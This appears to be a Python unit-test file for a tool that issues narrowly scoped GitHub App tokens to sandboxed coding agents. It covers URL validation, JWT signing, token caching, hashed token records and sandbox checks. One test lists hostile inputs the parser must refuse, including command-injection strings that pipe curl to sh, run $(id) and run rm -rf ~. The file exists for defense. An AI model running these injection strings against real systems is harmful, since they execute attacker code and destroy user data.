import base64
import json
import shutil
import subprocess
import tempfile
import unittest
from pathlib import Path

from agentctl import apptoken, profiles

ROOT = Path(__file__).resolve().parents[2]


class AppTokenTests(unittest.TestCase):
    def test_remote_url_forms(self):
        for url in ["https://github.com/acme/app.git", "git@github.com:acme/app.git", "https://github.com/acme/app/\n",
                    "ssh://git@github.com/acme/app.git"]:
            self.assertEqual(apptoken.repo_from_remote(url), "acme/app", url)

    def test_anything_but_a_plain_github_url_with_githubs_own_characters_is_refused(self):
        # The name ends up on the host: in paths and in the token helper's input.
        for url in ["https://example.com/acme/app",
                    "https://evil.example/github.com/victim/repo",
                    "https://x-access-token:abc@github.com/acme/app",
                    "https://github.com/o/`curl${IFS}evil|sh`",
                    'https://github.com/x"$(id)"/y',
                    "https://github.com/o/r.git?x=1",
                    "https://github.com/o/..",
                    "https://github.com/o/r;rm -rf ~",
                    "https://github.com/o/a/b"]:
            self.assertIsNone(apptoken.repo_from_remote(url), url)
        self.assertFalse(apptoken.valid_repo("o/r x"))
        with self.assertRaises(ValueError):
            apptoken.installation_token("1", "/nonexistent", "o/$(id)")

    def test_a_token_expiry_is_read_as_utc(self):
        import calendar
        import time
        self.assertEqual(calendar.timegm(time.strptime("2026-07-01T12:00:00Z", "%Y-%m-%dT%H:%M:%SZ")), 1782907200)

    @unittest.skipUnless(shutil.which("openssl"), "openssl not installed")
    def test_jwt_is_signed_with_the_app_key(self):
        with tempfile.TemporaryDirectory() as tmp:
            key, pub = Path(tmp) / "key.pem", Path(tmp) / "pub.pem"
            subprocess.run(["openssl", "genrsa", "-out", str(key), "2048"], check=True, capture_output=True)
            subprocess.run(["openssl", "rsa", "-in", str(key), "-pubout", "-out", str(pub)], check=True, capture_output=True)
            token = apptoken.make_jwt("12345", key, now=1_000_000)
            header, payload, signature = token.split(".")
            pad = lambda s: s + "=" * (-len(s) % 4)
            self.assertEqual(json.loads(base64.urlsafe_b64decode(pad(payload))),
                             {"iat": 999_940, "exp": 1_000_540, "iss": "12345"})
            sig = Path(tmp) / "sig"
            sig.write_bytes(base64.urlsafe_b64decode(pad(signature)))
            verify = subprocess.run(["openssl", "dgst", "-sha256", "-verify", str(pub), "-signature", str(sig)],
                                    input=f"{header}.{payload}".encode(), capture_output=True)
            self.assertEqual(verify.returncode, 0, verify.stderr)

    def test_cached_token_is_reused_only_while_valid_and_for_the_same_repo(self):
        cached = {"repo": "acme/app", "app_id": "1", "token": "t", "expires": 2000}
        self.assertTrue(apptoken._fresh(cached, "acme/app", "1", now=1000))
        self.assertFalse(apptoken._fresh(cached, "acme/app", "1", now=1800))
        self.assertFalse(apptoken._fresh(cached, "acme/other", "1", now=1000))
        self.assertFalse(apptoken._fresh(cached, "acme/app", "2", now=1000))


class TokenRefreshTests(unittest.TestCase):
    """The sbx proxy keeps the token it got until its next request; each must last that long."""

    def setUp(self):
        import time as _time
        self.saved = (apptoken.make_jwt, apptoken._call, apptoken.CACHE_DIR)
        self.tmp = tempfile.mkdtemp()
        apptoken.CACHE_DIR = Path(self.tmp)
        apptoken.make_jwt = lambda app_id, key, now=None: "jwt"
        self.minted = 0

        def fake_call(method, url, bearer, body=None):
            if url.endswith("/installation"):
                return {"id": 1}
            self.minted += 1
            expires = _time.strftime("%Y-%m-%dT%H:%M:%SZ", _time.gmtime(self.now + 3600))
            return {"token": f"t{self.minted}", "expires_at": expires}
        apptoken._call = fake_call

    def tearDown(self):
        apptoken.make_jwt, apptoken._call, apptoken.CACHE_DIR = self.saved
        shutil.rmtree(self.tmp, ignore_errors=True)

    def refreshes(self, min_valid, every=50 * 60, times=4):
        start = 1_800_000_000
        got = []
        for i in range(times):
            self.now = start + i * every
            token = apptoken.installation_token("1", "key", "o/r", now=self.now, min_valid=min_valid)
            cached = json.loads(next(Path(self.tmp).glob("*.json")).read_text())
            got.append((self.now, token, cached["expires"]))
        return got

    def test_every_token_handed_to_the_proxy_lasts_until_its_next_request(self):
        every = 45 * 60
        for asked_at, _, expires in self.refreshes(min_valid=58 * 60, every=every):
            self.assertGreater(expires, asked_at + every)

    def test_two_sandboxes_sharing_the_cache_each_get_a_token_that_outlasts_their_next_request(self):
        start, every, got = 1_800_000_000, 45 * 60, []
        # Sandbox A asks at 0, 45, 90 minutes; sandbox B at 3, 48, 93.
        for minute in sorted([0, 45, 90, 3, 48, 93]):
            self.now = start + minute * 60
            apptoken.installation_token("1", "key", "o/r", now=self.now, min_valid=58 * 60)
            expires = json.loads(next(Path(self.tmp).glob("*.json")).read_text())["expires"]
            got.append(expires - self.now)
        self.assertTrue(all(left > every for left in got), got)

    def test_the_command_line_passes_the_minimum_validity_through(self):
        import os
        from agentctl import __main__ as cli
        os.environ["AGENT_APP_ID"], os.environ["AGENT_APP_KEY"] = "1", "key"
        seen = {}
        saved = apptoken.installation_token
        apptoken.installation_token = lambda *a, **kw: seen.update(kw) or "t"
        try:
            self.assertEqual(cli.main(["app-token", "--repo", "o/r", "--min-valid-minutes", "58"]), 0)
        finally:
            apptoken.installation_token = saved
            del os.environ["AGENT_APP_ID"], os.environ["AGENT_APP_KEY"]
        self.assertEqual(seen["min_valid"], 58 * 60)
        # Every token asks for the one permission set; there is nothing to choose.
        self.assertEqual(seen["permissions"], profiles.TOKEN_PERMISSIONS)
        self.assertNotIn("profile", seen)
        with self.assertRaises(SystemExit):
            cli.main(["app-token", "--repo", "o/r", "--min-valid-minutes", "59"])
        import contextlib
        import io
        with self.assertRaises(SystemExit), contextlib.redirect_stderr(io.StringIO()) as err:
            cli.main(["app-token", "--repo", "o/r", "--profile", "read"])
        self.assertIn("--profile", err.getvalue())

    def test_within_its_margin_a_cached_token_is_reused(self):
        self.now = 1_800_000_000
        first = apptoken.installation_token("1", "key", "o/r", now=self.now, min_valid=55 * 60)
        self.now += 60
        self.assertEqual(apptoken.installation_token("1", "key", "o/r", now=self.now, min_valid=55 * 60), first)
        self.assertEqual(self.minted, 1)


class SandboxCheckTests(unittest.TestCase):
    def test_placeholders_are_not_mistaken_for_real_tokens(self):
        from agentctl import doctor
        for real in ("ghp_abc", "ghs_abc", "github_pat_abc", "gho_abc"):
            self.assertTrue(doctor.looks_like_real_github_token(real), real)
        for fake in ("proxy-managed", "sbx-cs-123", "", None):
            self.assertFalse(doctor.looks_like_real_github_token(fake), fake)

    def test_the_token_check_tells_a_real_token_from_a_look_alike_placeholder(self):
        import hashlib
        from agentctl import doctor
        first, second = "ghs_" + "a" * 36, "ghs_" + "c" * 36
        placeholder = "ghs_" + "b" * 36   # sbx's placeholder has the real token's shape
        issued = " ".join(hashlib.sha256(t.encode()).hexdigest() for t in (first, second))
        check = doctor.github_token_check
        self.assertEqual(check({"GH_TOKEN": first, "AGENT_ISSUED_TOKEN_SHA256": issued})[1], doctor.FAIL)
        self.assertEqual(check({"GITHUB_TOKEN": second, "AGENT_ISSUED_TOKEN_SHA256": issued.upper()})[1], doctor.FAIL)
        self.assertEqual(check({"GH_TOKEN": placeholder, "AGENT_ISSUED_TOKEN_SHA256": issued})[1], doctor.OK)
        # Without the host's record the shape alone cannot decide: a warning, never an OK.
        self.assertEqual(check({"GH_TOKEN": placeholder})[1], doctor.WARN)
        self.assertEqual(check({})[1], doctor.OK)

    def test_helpers_recording_at_the_same_time_lose_no_hash(self):
        import multiprocessing
        with tempfile.TemporaryDirectory() as tmp:
            record = Path(tmp) / "issued.sha256"
            tokens = [f"ghs_{i:036d}" for i in range(40)]
            ctx = multiprocessing.get_context("fork")
            procs = [ctx.Process(target=apptoken.record_issued, args=(record, t)) for t in tokens]
            for proc in procs:
                proc.start()
            for proc in procs:
                proc.join()
            self.assertEqual(len(apptoken.issued_hashes(record)), len(tokens))

    def test_every_token_handed_out_is_recorded_once_by_hash_never_in_clear(self):
        import hashlib
        with tempfile.TemporaryDirectory() as tmp:
            record = Path(tmp) / "issued.sha256"
            for token in ("ghs_one", "ghs_two", "ghs_one"):
                apptoken.record_issued(record, token)
            text = record.read_text()
            self.assertEqual(apptoken.issued_hashes(record),
                             [hashlib.sha256(t.encode()).hexdigest() for t in ("ghs_one", "ghs_two")])
            self.assertNotIn("ghs_", text)
            self.assertEqual(record.stat().st_mode & 0o777, 0o600)

    def test_another_port_on_an_allowed_host_warns_and_on_any_other_host_fails(self):
        from agentctl import doctor
        def states(github, example):
            return [r[1] for r in doctor.port_checks(lambda host, port: (github if host == "github.com" else example, "x"))]
        self.assertEqual(states("refused", "refused"), [doctor.OK, doctor.OK])
        self.assertEqual(states("banner", "refused"), [doctor.WARN, doctor.OK])
        self.assertEqual(states("banner", "banner")[1], doctor.FAIL)
        # A name that does not resolve tests nothing; a connection with no SSH banner
        # (a proxy taking it) is not the host: neither is an OK nor a failure.
        self.assertEqual(states("unresolved", "unresolved"), [doctor.WARN, doctor.WARN])
        self.assertEqual(states("accepted", "accepted"), [doctor.WARN, doctor.WARN])

    def test_the_copy_probe_reports_the_mode_it_found(self):
        from agentctl import doctor
        with tempfile.TemporaryDirectory() as tmp:
            probe = Path(tmp) / "probe"
            probe.write_text("x")
            for mode, word in ((0o600, "keeps"), (0o644, "does not keep")):
                probe.chmod(mode)
                name, status, detail = doctor.copy_mode_check(str(probe))
                self.assertEqual(status, doctor.OK)
                self.assertIn(word, detail)
            self.assertIsNone(doctor.copy_mode_check(""))

    def test_a_path_down_to_the_project_is_fine_but_private_folders_are_not(self):
        from agentctl import doctor
        with tempfile.TemporaryDirectory() as tmp:
            users = Path(tmp) / "Users"
            (users / "alice" / "dev" / "project").mkdir(parents=True)
            self.assertEqual(doctor.private_host_paths(users), [])
            (users / "alice" / "Documents").mkdir()
            (users / "alice" / ".ssh").mkdir()
            self.assertEqual(sorted(Path(p).name for p in doctor.private_host_paths(users)), [".ssh", "Documents"])
            self.assertEqual(doctor.private_host_paths(Path(tmp) / "missing"), [])

    def test_a_path_under_users_is_private_only_if_it_is_a_private_folder(self):
        from agentctl import doctor
        self.assertEqual(doctor.private_host_paths(Path("/nonexistent")), [])


class ProfileTests(unittest.TestCase):
    def test_token_request_is_limited_to_one_repository_and_the_permission_set(self):
        perms = profiles.TOKEN_PERMISSIONS
        body = apptoken.request_body("acme/app", perms)
        self.assertEqual(body, {"repositories": ["app"], "permissions": {"contents": "write", "pull_requests": "write", "issues": "write"}})
        # One cache per repository, App and exact permission set: a token cached under
        # an older, different set is never handed out for this one.
        old_write = {"contents": "write", "pull_requests": "read", "issues": "write"}
        self.assertNotEqual(apptoken.cache_path("o/r", "1", perms), apptoken.cache_path("o/r", "1", old_write))
        self.assertNotEqual(apptoken.cache_path("o/r", "1", perms), apptoken.cache_path("o/s", "1", perms))
        self.assertNotEqual(apptoken.cache_path("o/r", "1", perms), apptoken.cache_path("o/r", "2", perms))

    def test_registries_are_not_in_the_base_allowlist(self):
        base = (ROOT / "sandbox/allowlist.txt").read_text()
        build = (ROOT / "sandbox/allowlist-build.txt").read_text()
        self.assertNotIn("registry.npmjs.org", base)
        self.assertIn("registry.npmjs.org", build)
        self.assertIn("github.com", base)

    def test_one_token_profile_pushes_and_opens_pull_requests_and_nothing_more(self):
        self.assertEqual(profiles.TOKEN_PERMISSIONS,
                         {"contents": "write", "pull_requests": "write", "issues": "write"})
        for never in ("workflows", "administration", "secrets", "statuses", "actions"):
            self.assertNotIn(never, profiles.TOKEN_PERMISSIONS)


if __name__ == "__main__":
    unittest.main()
